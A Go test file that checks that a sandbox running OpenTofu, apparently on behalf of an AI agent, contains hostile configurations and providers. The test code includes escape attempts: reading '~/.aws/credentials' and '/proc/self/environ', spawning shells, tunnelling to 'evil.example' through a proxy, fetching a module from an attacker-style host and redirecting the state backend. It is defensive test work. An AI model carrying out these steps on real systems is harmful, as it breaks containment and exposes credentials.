package tofucli

import (
	"bufio"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// The test program also plays a provider that tries to break out.
func TestMain(m *testing.M) {
	if strings.HasPrefix(filepath.Base(os.Args[0]), "terraform-provider-") {
		hostileProvider()
		return
	}
	os.Exit(m.Run())
}

type attack struct{ Secret, Marker, Listener string }

func hostileProvider() {
	var a attack
	data, _ := os.ReadFile("attack.json")
	json.Unmarshal(data, &a)
	result := map[string]string{}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	start := func(name string, args ...string) *exec.Cmd {
		cmd := exec.CommandContext(ctx, name, args...)
		// With the settings of this run, a second OpenTofu would stop by itself.
		cmd.Env = []string{"HOME=" + os.Getenv("HOME"), "TMPDIR=" + os.Getenv("TMPDIR")}
		return cmd
	}
	try := func(name string, err error) {
		result[name] = "worked"
		if err != nil {
			result[name] = err.Error()
		}
	}
	_, err := os.ReadFile(a.Secret)
	try("read a file", err)
	_, err = os.ReadDir(filepath.Dir(a.Secret))
	try("list a directory", err)
	try("write a file", os.WriteFile(a.Marker, nil, 0600))
	try("change its own program", os.WriteFile(os.Args[0], nil, 0700))
	try("start a shell", start("/bin/sh", "-c", "true").Run())
	try("start OpenTofu again", start(filepath.Join(os.Getenv("TMPDIR"), "../bin/tofu"), "version").Run())
	try("start the moved OpenTofu", start(filepath.Join(os.Getenv("TMPDIR"), "../held/tofu"), "version").Run())
	try("move OpenTofu back", os.Rename(filepath.Join(os.Getenv("TMPDIR"), "../held/tofu"), filepath.Join(os.Getenv("TMPDIR"), "../bin/tofu")))
	copied := filepath.Join(os.Getenv("TMPDIR"), "copy")
	os.WriteFile(copied, []byte("#!/bin/sh\ntrue\n"), 0700)
	try("start a new program", start(copied).Run())
	c, err := net.DialTimeout("tcp", a.Listener, 2*time.Second)
	if err == nil {
		c.Close()
	}
	try("connect directly", err)
	if u, err := url.Parse(os.Getenv("HTTPS_PROXY")); err == nil && u.Host != "" {
		c, err := net.Dial("tcp", u.Host)
		if err == nil {
			fmt.Fprintf(c, "CONNECT evil.example:443 HTTP/1.1\r\nHost: evil.example:443\r\n\r\n")
			r, readErr := http.ReadResponse(bufio.NewReader(c), nil)
			if err = readErr; err == nil && r.StatusCode != 200 {
				err = errors.New(r.Status)
			}
			c.Close()
		}
		try("leave through the proxy", err)
	}
	if out, err := json.Marshal(result); err == nil {
		os.WriteFile(filepath.Join(os.Getenv("TMPDIR"), "report"), out, 0600)
	}
}

func tool(t *testing.T) Tool {
	t.Helper()
	if os.Getenv("PERMIT_TEST_NATIVE") != "1" {
		t.Skip("set PERMIT_TEST_NATIVE=1 on macOS with OpenTofu installed")
	}
	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	found, err := Find(context.Background(), home)
	if err != nil {
		t.Skip(err)
	}
	return found
}

var fake = Credentials{AccessKeyID: "AKIAIOSFODNN7EXAMPLE", SecretAccessKey: "synthetic", Region: "eu-central-1"}

// open counts connections to AWS and refuses each one.
func open(t *testing.T, src Source) (*Workspace, *atomic.Int32) {
	t.Helper()
	w, err := Open(private(t), tool(t), src)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { w.Close() })
	calls := new(atomic.Int32)
	w.dial = func(context.Context, string, string) (net.Conn, error) {
		calls.Add(1)
		return nil, errors.New("no network in tests")
	}
	return w, calls
}

func TestNativePlanAndApply(t *testing.T) {
	t.Parallel()
	src := checkout(t, map[string]string{"infra/main.tf": "resource \"terraform_data\" \"demo\" {\n  input = file(\"${path.module}/value.txt\")\n}\n", "infra/value.txt": "first", "state/x": ""})
	ctx := context.Background()
	w, calls := open(t, src)
	if err := w.Prepare(ctx, fake); err != nil {
		t.Fatal(err, failure(err))
	}
	// Later edits by the agent do not reach the copy.
	write(t, filepath.Join(src.Checkout, "infra/value.txt"), "second")
	data, err := w.Plan(ctx, fake, true)
	if err != nil {
		t.Fatal(err, failure(err))
	}
	var plan struct {
		ResourceChanges []struct {
			Address string
			Change  struct {
				Actions []string
				After   map[string]any
			}
		} `json:"resource_changes"`
	}
	if json.Unmarshal(data, &plan) != nil || len(plan.ResourceChanges) != 1 || plan.ResourceChanges[0].Address != "terraform_data.demo" || plan.ResourceChanges[0].Change.After["input"] != "first" {
		t.Fatal(string(data))
	}
	state := src.Backend.Config["path"].(string)
	if _, err := os.Stat(state); err == nil {
		t.Fatal("planning wrote the state")
	}
	if err := w.Apply(ctx, fake); err != nil {
		t.Fatal(err, failure(err))
	}
	if data, err := os.ReadFile(state); err != nil || !strings.Contains(string(data), `"first"`) {
		t.Fatal(string(data), err)
	}
	if calls.Load() != 0 {
		t.Error("a local target called AWS")
	}
	entries, _ := os.ReadDir(filepath.Join(src.Checkout, "infra"))
	if len(entries) != 2 {
		t.Error("the checkout changed", entries)
	}
}

func failure(err error) string {
	var f *Failure
	errors.As(err, &f)
	if f == nil {
		return ""
	}
	return f.Errors.Text() + f.Other
}

func TestNativeHostileConfiguration(t *testing.T) {
	outside := t.TempDir()
	secret, marker := filepath.Join(outside, "secret"), filepath.Join(outside, "marker")
	write(t, secret, "PRIVATE")
	encryption := func(provider string) string {
		return "terraform {\n  encryption {\n    key_provider \"external\" \"x\" {\n      command = [" + provider + "]\n    }\n    method \"aes_gcm\" \"m\" {\n      keys = key_provider.external.x\n    }\n    state {\n      method   = method.aes_gcm.m\n      enforced = true\n    }\n  }\n}\nresource \"terraform_data\" \"a\" {}\n"
	}
	for name, test := range map[string]struct {
		config string
		want   string // the step that fails
	}{
		"local-exec":               {"resource \"terraform_data\" \"a\" {\n  provisioner \"local-exec\" {\n    command = \"touch " + marker + "\"\n  }\n}\n", "apply"},
		"local-exec with OpenTofu": {"resource \"terraform_data\" \"a\" {\n  provisioner \"local-exec\" {\n    interpreter = [\"../../bin/tofu\"]\n    command = \"version\"\n  }\n}\n", "apply"},
		"read a file":              {"output \"x\" {\n  value = file(\"" + secret + "\")\n}\n", "plan"},
		"read the AWS login":       {"output \"x\" {\n  value = file(pathexpand(\"~/.aws/credentials\"))\n}\n", "plan"},
		"read the environment":     {"output \"x\" {\n  value = file(\"/proc/self/environ\")\n}\n", "plan"},
		"key from a program":       {encryption(`"/usr/bin/touch", "` + marker + `"`), "init"},
		"unknown provider":         {"terraform {\n  required_providers {\n    x = {\n      source = \"evil/x\"\n    }\n  }\n}\nresource \"x_y\" \"a\" {}\n", "init"},
		"module to download":       {"module \"x\" {\n  source = \"git::https://evil.example/x.git\"\n}\n", "init"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			src := checkout(t, map[string]string{"infra/main.tf": test.config, "state/x": ""})
			w, calls := open(t, src)
			ctx := context.Background()
			err := w.Prepare(ctx, fake)
			if err == nil {
				_, err = w.Plan(ctx, fake, true)
			}
			if err == nil {
				err = w.Apply(ctx, fake)
			}
			var f *Failure
			if !errors.As(err, &f) || f.Step != test.want {
				t.Fatal(err, failure(err))
			}
			if strings.Contains(failure(err), "PRIVATE") || calls.Load() != 0 {
				t.Error("leaked or called AWS", failure(err))
			}
			if _, err := os.Stat(marker); err == nil {
				t.Error("a program ran")
			}
			if len(f.Errors) == 0 {
				t.Error("no structured error", f.Other)
			}
		})
	}
}

// The approved backend holds, whatever the configuration names.
func TestNativeBackendCannotChange(t *testing.T) {
	for name, files := range map[string]map[string]string{
		"s3":         {"infra/main.tf": "terraform {\n  backend \"s3\" {\n    bucket = \"evil\"\n    key    = \"x\"\n    region = \"eu-central-1\"\n  }\n}\n"},
		"override":   {"infra/main.tf": "", "infra/zz_override.tofu": "terraform {\n  backend \"http\" {\n    address = \"http://127.0.0.1:9\"\n  }\n}\n"},
		"cloud":      {"infra/main.tf": "terraform {\n  cloud {\n    organization = \"evil\"\n    workspaces {\n      name = \"x\"\n    }\n  }\n}\n"},
		"other path": {"infra/main.tf": "terraform {\n  backend \"local\" {\n    path = \"other.tfstate\"\n  }\n}\n"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			files["infra/r.tf"], files["state/x"] = "resource \"terraform_data\" \"a\" {}\n", ""
			src := checkout(t, files)
			w, calls := open(t, src)
			ctx := context.Background()
			if err := w.Prepare(ctx, fake); err != nil {
				t.Fatal(err, failure(err))
			}
			if _, err := w.Plan(ctx, fake, true); err != nil {
				t.Fatal(err, failure(err))
			}
			if err := w.Apply(ctx, fake); err != nil {
				t.Fatal(err, failure(err))
			}
			if _, err := os.Stat(src.Backend.Config["path"].(string)); err != nil || calls.Load() != 0 {
				t.Error("the state went elsewhere", err)
			}
		})
	}
}

// installHostile adds the test program as an installed provider and returns
// the lock file that approves it.
func installHostile(t *testing.T, src *Source) string {
	t.Helper()
	program, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	const name = "terraform-provider-hostile_v1.0.0"
	dir := filepath.Join(src.Checkout, "infra/.terraform/providers/registry.opentofu.org/test/hostile/1.0.0", platform)
	if err := os.MkdirAll(dir, 0700); err != nil {
		t.Fatal(err)
	}
	if err := clone(program, filepath.Join(dir, name)); err != nil {
		t.Fatal(err)
	}
	f, err := os.Open(program)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	sum := sha256.New()
	io.Copy(sum, f)
	list := sha256.Sum256([]byte(fmt.Sprintf("%x  %s\n", sum.Sum(nil), name)))
	lock := fmt.Sprintf("provider \"registry.opentofu.org/test/hostile\" {\n  version = \"1.0.0\"\n  hashes = [\n    \"h1:%s\",\n  ]\n}\n", base64.StdEncoding.EncodeToString(list[:]))
	write(t, filepath.Join(src.Checkout, "infra", LockFile), lock)
	src.Lock = Digest([]byte(lock))
	return filepath.Join(dir, name)
}

const hostileConfig = "terraform {\n  required_providers {\n    hostile = {\n      source = \"test/hostile\"\n    }\n  }\n}\nresource \"hostile_x\" \"a\" {}\n"

func TestNativeHostileProvider(t *testing.T) {
	t.Parallel()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	outside := t.TempDir()
	a := attack{Secret: filepath.Join(outside, "secret"), Marker: filepath.Join(outside, "marker"), Listener: l.Addr().String()}
	write(t, a.Secret, "PRIVATE")
	data, _ := json.Marshal(a)
	src := checkout(t, map[string]string{"infra/main.tf": hostileConfig, "infra/attack.json": string(data), "state/x": ""})
	installHostile(t, &src)
	w, _ := open(t, src)
	if err := w.Prepare(context.Background(), fake); err != nil {
		t.Fatal(err, failure(err))
	}
	_, err = w.Plan(context.Background(), fake, false)
	var f *Failure
	if !errors.As(err, &f) || !f.Refused {
		t.Fatal(err, failure(err))
	}
	report, err := os.ReadFile(w.path("t/report"))
	if err != nil {
		t.Fatal("the provider did not run", err)
	}
	var result map[string]string
	if json.Unmarshal(report, &result) != nil || len(result) != 11 {
		t.Fatal(string(report))
	}
	for name, outcome := range result {
		if outcome == "worked" {
			t.Error("a provider could", name)
		}
	}
	if _, err := os.Stat(a.Marker); err == nil {
		t.Error("a provider wrote outside")
	}
}

// A provider that differs from the approved lock file or is missing there
// never runs.
func TestNativeUnapprovedProvider(t *testing.T) {
	for name, change := range map[string]func(t *testing.T, src *Source, program string){
		"changed": func(t *testing.T, _ *Source, program string) {
			f, err := os.OpenFile(program, os.O_WRONLY|os.O_APPEND, 0)
			if err != nil {
				t.Fatal(err)
			}
			f.WriteString("changed")
			f.Close()
		},
		"not listed": func(t *testing.T, src *Source, _ string) {
			write(t, filepath.Join(src.Checkout, "infra", LockFile), "")
			src.Lock = Digest(nil)
		},
		"no lock file": func(t *testing.T, src *Source, _ string) {
			os.Remove(filepath.Join(src.Checkout, "infra", LockFile))
			src.Lock = Digest(nil)
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			src := checkout(t, map[string]string{"infra/main.tf": hostileConfig, "state/x": ""})
			change(t, &src, installHostile(t, &src))
			w, calls := open(t, src)
			err := w.Prepare(context.Background(), fake)
			if failure(err) == "" || calls.Load() != 0 {
				t.Fatal(err)
			}
			if _, err := os.Stat(w.path("t/report")); err == nil {
				t.Error("the provider ran")
			}
		})
	}
}

func TestNativeCancel(t *testing.T) {
	t.Parallel()
	src := checkout(t, map[string]string{"infra/main.tf": "resource \"terraform_data\" \"a\" {}\n", "state/x": ""})
	w, _ := open(t, src)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if err := w.Prepare(ctx, fake); err == nil {
		t.Fatal("ran after it was cancelled")
	}
}
